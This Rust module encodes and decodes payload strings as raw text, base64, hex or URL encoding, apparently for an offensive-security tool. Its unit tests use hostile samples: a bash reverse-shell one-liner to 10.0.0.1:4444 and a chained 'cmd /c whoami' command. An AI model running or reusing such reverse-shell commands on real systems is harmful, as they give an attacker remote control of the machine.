//! Payload encoding and decoding in multiple output formats.

use crate::OutputFormat;
use base64::Engine;

/// Encode a raw payload string into the specified format.
pub fn encode_payload(payload: &str, format: &OutputFormat) -> String {
    match format {
        OutputFormat::Raw => payload.to_string(),
        OutputFormat::Base64 => {
            base64::engine::general_purpose::STANDARD.encode(payload.as_bytes())
        }
        OutputFormat::Hex => hex::encode(payload.as_bytes()),
        OutputFormat::Url => urlencoding::encode(payload).into_owned(),
    }
}

/// Decode an encoded payload back to plaintext.
pub fn decode_payload(data: &str, format: &OutputFormat) -> String {
    match format {
        OutputFormat::Raw => data.to_string(),
        OutputFormat::Base64 => {
            match base64::engine::general_purpose::STANDARD.decode(data.trim()) {
                Ok(bytes) => String::from_utf8_lossy(&bytes).into_owned(),
                Err(e) => format!("Error: base64 decode failed: {}", e),
            }
        }
        OutputFormat::Hex => match hex::decode(data.trim()) {
            Ok(bytes) => String::from_utf8_lossy(&bytes).into_owned(),
            Err(e) => format!("Error: hex decode failed: {}", e),
        },
        OutputFormat::Url => urlencoding::decode(data)
            .unwrap_or_else(|e| format!("Error: URL decode failed: {}", e).into())
            .into_owned(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn roundtrip_base64() {
        let original = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1";
        let encoded = encode_payload(original, &OutputFormat::Base64);
        let decoded = decode_payload(&encoded, &OutputFormat::Base64);
        assert_eq!(original, decoded);
    }

    #[test]
    fn roundtrip_hex() {
        let original = "test payload";
        let encoded = encode_payload(original, &OutputFormat::Hex);
        let decoded = decode_payload(&encoded, &OutputFormat::Hex);
        assert_eq!(original, decoded);
    }

    #[test]
    fn roundtrip_url() {
        let original = "cmd /c whoami & echo hello";
        let encoded = encode_payload(original, &OutputFormat::Url);
        let decoded = decode_payload(&encoded, &OutputFormat::Url);
        assert_eq!(original, decoded);
    }

    #[test]
    fn raw_passthrough() {
        let original = "no encoding";
        let encoded = encode_payload(original, &OutputFormat::Raw);
        assert_eq!(original, encoded);
    }
}
